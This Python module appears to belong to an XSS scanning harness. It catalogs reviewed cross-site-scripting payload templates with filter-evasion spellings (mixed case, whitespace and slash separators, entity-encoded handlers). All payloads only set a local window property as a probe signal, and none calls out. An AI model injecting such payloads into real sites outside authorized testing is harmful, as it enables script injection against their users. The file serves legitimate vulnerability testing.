"""Small, reviewed execution-signal templates adapted from operator examples.

The source list contains many spellings of the same browser behavior, including
manual-interaction and network-delivery payloads.  This catalog only produces
automatic, same-page signals.  It does not by itself prove that a target
executed a payload; the HTTP and browser evidence chain remains mandatory.
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field

_SIGNAL = "__HARNESS_SIGNAL__"
_PROBE_ID = re.compile(r"__xss_probe_[A-Za-z0-9_]{12,48}\Z")
_CONTEXTS = frozenset({"html_text", "quoted_attr", "dom_query", "dom_fragment"})


def stored_img_onerror_canary(probe_id: str) -> str:
    """The automatic stored-probe value `xss_probe_plan` (mode stored) emits for a probe ID:
    a malformed data image whose error handler sets one window property. No network, no
    interaction, no data leaves the page."""
    if _PROBE_ID.fullmatch(probe_id) is None:
        raise ValueError("invalid stored probe ID")
    return f'<img src="data:image/png;base64,AA" onerror="window.{probe_id}=1">'

_HTML_CONTEXTS = frozenset({"html_text", "quoted_attr"})
_ALL_CONTEXTS = _CONTEXTS
_TAGS = frozenset({"script", "img", "svg", "audio", "video", "iframe", "details"})
_VARIANT_KINDS = frozenset(
    {
        "base", "tag_case", "tag_space", "attr_case", "attr_quote", "attr_space",
        "attr_order", "entity_handler", "script_type", "script_comment", "event_alt",
        "tag_slash",
    }
)


@dataclass(frozen=True, slots=True)
class VettedTemplate:
    """One bounded, automatic payload family with an exact probe signal."""

    template_id: str
    contexts: frozenset[str]
    tag: str
    markup: str = field(repr=False)
    trigger: str = "automatic"
    family: str = ""
    variant_kind: str = "base"

    def __post_init__(self) -> None:
        if not self.family:
            object.__setattr__(self, "family", self.tag)
        if (
            re.fullmatch(r"[a-z][a-z0-9_]{2,79}", self.template_id) is None
            or not self.contexts
            or not self.contexts <= _CONTEXTS
            or self.tag not in _TAGS
            or self.markup.count(_SIGNAL) != 1
            or self.trigger != "automatic"
            or self.family != self.tag
            or self.variant_kind not in _VARIANT_KINDS
        ):
            raise ValueError("invalid XSS execution template")

    def render(self, probe_id: str, quote: str = "") -> str:
        """Create a unique, inert execution signal for one input candidate.

        `quote` is the measured enclosing attribute quote when escaping a
        quoted attribute; no guessed quote or external URL is introduced here.
        """
        if not isinstance(probe_id, str) or _PROBE_ID.fullmatch(probe_id) is None:
            raise ValueError("invalid unique probe ID")
        if quote not in {"", "'", '"'} or (quote and "quoted_attr" not in self.contexts):
            raise ValueError("unsupported attribute breakout quote")
        prefix = quote + ">" if quote else ""
        return prefix + self.markup.replace(_SIGNAL, f"window.{probe_id}=1")


# The order goes from ordinary syntax to distinct parser/event families.  Every
# src is a local data URL; no template sends a request or reads a secret.
_CATALOG: tuple[VettedTemplate, ...] = (
    VettedTemplate(
        "script_plain_v1",
        _HTML_CONTEXTS,
        "script",
        "<script>__HARNESS_SIGNAL__</script>",
    ),
    VettedTemplate(
        "img_data_onerror_v1",
        _ALL_CONTEXTS,
        "img",
        '<img src="data:image/png;base64,AA" onerror="__HARNESS_SIGNAL__">',
    ),
    VettedTemplate(
        "svg_onload_v1",
        _HTML_CONTEXTS,
        "svg",
        '<svg onload="__HARNESS_SIGNAL__"></svg>',
    ),
    VettedTemplate(
        "script_type_v1",
        _HTML_CONTEXTS,
        "script",
        '<script type="text/javascript">__HARNESS_SIGNAL__</script>',
        variant_kind="script_type",
    ),
    VettedTemplate(
        "script_tab_v1",
        _HTML_CONTEXTS,
        "script",
        "<script\t>__HARNESS_SIGNAL__</script>",
        variant_kind="tag_space",
    ),
    VettedTemplate(
        "script_newline_v1",
        _HTML_CONTEXTS,
        "script",
        "<script\n>__HARNESS_SIGNAL__</script>",
        variant_kind="tag_space",
    ),
    VettedTemplate(
        "script_formfeed_v1",
        _HTML_CONTEXTS,
        "script",
        "<script\f>__HARNESS_SIGNAL__</script>",
        variant_kind="tag_space",
    ),
    VettedTemplate(
        "script_mixed_case_v1",
        _HTML_CONTEXTS,
        "script",
        "<ScRiPt>__HARNESS_SIGNAL__</ScRiPt>",
        variant_kind="tag_case",
    ),
    VettedTemplate(
        "img_mixed_case_v1",
        _ALL_CONTEXTS,
        "img",
        '<IMG SRC="data:image/png;base64,AA" OnErRoR="__HARNESS_SIGNAL__">',
        variant_kind="tag_case",
    ),
    VettedTemplate(
        "img_single_quote_v1",
        _ALL_CONTEXTS,
        "img",
        "<img src='data:image/png;base64,AA' onerror='__HARNESS_SIGNAL__'>",
        variant_kind="attr_quote",
    ),
    VettedTemplate(
        "img_unquoted_handler_v1",
        _ALL_CONTEXTS,
        "img",
        '<img src="data:image/png;base64,AA" onerror=__HARNESS_SIGNAL__>',
        variant_kind="attr_quote",
    ),
    VettedTemplate(
        "svg_mixed_case_v1",
        _HTML_CONTEXTS,
        "svg",
        '<SVG OnLoAd="__HARNESS_SIGNAL__"></SVG>',
        variant_kind="tag_case",
    ),
    VettedTemplate(
        "svg_unquoted_handler_v1",
        _HTML_CONTEXTS,
        "svg",
        "<svg onload=__HARNESS_SIGNAL__></svg>",
        variant_kind="attr_quote",
    ),
    VettedTemplate(
        "audio_data_onerror_v1",
        _ALL_CONTEXTS,
        "audio",
        '<audio src="data:audio/wav;base64,AA" onerror="__HARNESS_SIGNAL__"></audio>',
    ),
    VettedTemplate(
        "video_data_onerror_v1",
        _ALL_CONTEXTS,
        "video",
        '<video src="data:video/mp4;base64,AA" onerror="__HARNESS_SIGNAL__"></video>',
    ),
    VettedTemplate(
        "iframe_srcdoc_onload_v1",
        _ALL_CONTEXTS,
        "iframe",
        '<iframe srcdoc="" onload="__HARNESS_SIGNAL__"></iframe>',
    ),
    # Each spelling below was tested independently in a local Chromium page.
    # Script and SVG elements are excluded from innerHTML-based DOM contexts.
    VettedTemplate(
        "script_cr_v1", _HTML_CONTEXTS, "script",
        "<script\r>__HARNESS_SIGNAL__</script>", variant_kind="tag_space",
    ),
    VettedTemplate(
        "script_type_unquoted_v1", _HTML_CONTEXTS, "script",
        "<script type=text/javascript>__HARNESS_SIGNAL__</script>",
        variant_kind="script_type",
    ),
    VettedTemplate(
        "script_type_single_v1", _HTML_CONTEXTS, "script",
        "<script type='text/javascript'>__HARNESS_SIGNAL__</script>",
        variant_kind="script_type",
    ),
    VettedTemplate(
        "script_language_v1", _HTML_CONTEXTS, "script",
        "<script language=javascript>__HARNESS_SIGNAL__</script>",
        variant_kind="script_type",
    ),
    VettedTemplate(
        "script_comment_v1", _HTML_CONTEXTS, "script",
        "<script><!--\n__HARNESS_SIGNAL__\n//--></script>",
        variant_kind="script_comment",
    ),
    VettedTemplate(
        "script_async_v1", _HTML_CONTEXTS, "script",
        "<script async>__HARNESS_SIGNAL__</script>",
        variant_kind="script_type",
    ),
    VettedTemplate(
        "script_defer_v1", _HTML_CONTEXTS, "script",
        "<script defer>__HARNESS_SIGNAL__</script>",
        variant_kind="script_type",
    ),
    VettedTemplate(
        "img_attr_order_v1", _ALL_CONTEXTS, "img",
        '<img onerror="__HARNESS_SIGNAL__" src="data:image/png;base64,AA">',
        variant_kind="attr_order",
    ),
    VettedTemplate(
        "img_attr_space_v1", _ALL_CONTEXTS, "img",
        '<img src="data:image/png;base64,AA" onerror = "__HARNESS_SIGNAL__">',
        variant_kind="attr_space",
    ),
    VettedTemplate(
        "img_tag_tab_v1", _ALL_CONTEXTS, "img",
        '<img\tsrc="data:image/png;base64,AA" onerror="__HARNESS_SIGNAL__">',
        variant_kind="tag_space",
    ),
    VettedTemplate(
        "img_tag_newline_v1", _ALL_CONTEXTS, "img",
        '<img\nsrc="data:image/png;base64,AA" onerror="__HARNESS_SIGNAL__">',
        variant_kind="tag_space",
    ),
    VettedTemplate(
        "img_handler_semicolon_v1", _ALL_CONTEXTS, "img",
        '<img src="data:image/png;base64,AA" onerror=";__HARNESS_SIGNAL__">',
        variant_kind="attr_space",
    ),
    VettedTemplate(
        "img_handler_entity_v1", _ALL_CONTEXTS, "img",
        '<img src="data:image/png;base64,AA" onerror="&#59;__HARNESS_SIGNAL__">',
        variant_kind="entity_handler",
    ),
    VettedTemplate(
        "svg_quote_single_v1", _HTML_CONTEXTS, "svg",
        "<svg onload='__HARNESS_SIGNAL__'></svg>",
        variant_kind="attr_quote",
    ),
    VettedTemplate(
        "svg_self_close_v1", _HTML_CONTEXTS, "svg",
        '<svg onload="__HARNESS_SIGNAL__"/>',
        variant_kind="attr_space",
    ),
    VettedTemplate(
        "svg_attr_space_v1", _HTML_CONTEXTS, "svg",
        '<svg onload = "__HARNESS_SIGNAL__"></svg>',
        variant_kind="attr_space",
    ),
    VettedTemplate(
        "audio_quote_single_v1", _ALL_CONTEXTS, "audio",
        "<audio src='data:audio/wav;base64,AA' onerror='__HARNESS_SIGNAL__'></audio>",
        variant_kind="attr_quote",
    ),
    VettedTemplate(
        "video_quote_single_v1", _ALL_CONTEXTS, "video",
        "<video src='data:video/mp4;base64,AA' onerror='__HARNESS_SIGNAL__'></video>",
        variant_kind="attr_quote",
    ),
    VettedTemplate(
        "iframe_attr_order_v1", _ALL_CONTEXTS, "iframe",
        '<iframe onload="__HARNESS_SIGNAL__" srcdoc=""></iframe>',
        variant_kind="attr_order",
    ),
    VettedTemplate(
        "iframe_quote_single_v1", _ALL_CONTEXTS, "iframe",
        "<iframe srcdoc='' onload='__HARNESS_SIGNAL__'></iframe>",
        variant_kind="attr_quote",
    ),
    VettedTemplate(
        "details_open_toggle_v1", _ALL_CONTEXTS, "details",
        '<details open ontoggle="__HARNESS_SIGNAL__"><summary>x</summary></details>',
        variant_kind="event_alt",
    ),
    # Selected from the current PayloadsAllTheThings XSS Intruders families:
    # parser separators, media source errors, and automatic focus/toggle events.
    # All payloads still use a single local signal and no outbound destination.
    VettedTemplate(
        "svg_slash_onload_v1", _HTML_CONTEXTS, "svg",
        '<svg/onload="__HARNESS_SIGNAL__"></svg>', variant_kind="tag_slash",
    ),
    VettedTemplate(
        "svg_formfeed_onload_v1", _HTML_CONTEXTS, "svg",
        '<svg\fonload="__HARNESS_SIGNAL__"></svg>', variant_kind="tag_space",
    ),
    VettedTemplate(
        "img_slash_src_v1", _ALL_CONTEXTS, "img",
        '<img/src="data:image/png;base64,AA" onerror="__HARNESS_SIGNAL__">',
        variant_kind="tag_slash",
    ),
    VettedTemplate(
        "img_slash_handler_v1", _ALL_CONTEXTS, "img",
        '<img src="data:image/png;base64,AA"/onerror="__HARNESS_SIGNAL__">',
        variant_kind="tag_slash",
    ),
    VettedTemplate(
        "video_source_onerror_v1", _ALL_CONTEXTS, "video",
        '<video><source src="data:video/mp4;base64,AA" '
        'onerror="__HARNESS_SIGNAL__"></video>',
        variant_kind="event_alt",
    ),
    VettedTemplate(
        "audio_source_onerror_v1", _ALL_CONTEXTS, "audio",
        '<audio><source src="data:audio/wav;base64,AA" '
        'onerror="__HARNESS_SIGNAL__"></audio>',
        variant_kind="event_alt",
    ),
    VettedTemplate(
        "details_slash_open_toggle_v1", _ALL_CONTEXTS, "details",
        '<details/open/ontoggle="__HARNESS_SIGNAL__"><summary>x</summary></details>',
        variant_kind="tag_slash",
    ),
)

# Compatibility for CLI schema bounds; this follows the vetted catalog as it
# grows, instead of representing a claimed optimal number of attack attempts.
MAX_EXPANDED_PROBES = len(_CATALOG)


def candidate_templates(context: str) -> tuple[VettedTemplate, ...]:
    """Return only the reviewed automatic families for one observed context."""
    if context not in _CONTEXTS:
        raise ValueError("unsupported XSS reflection context")
    return tuple(item for item in _CATALOG if context in item.contexts)
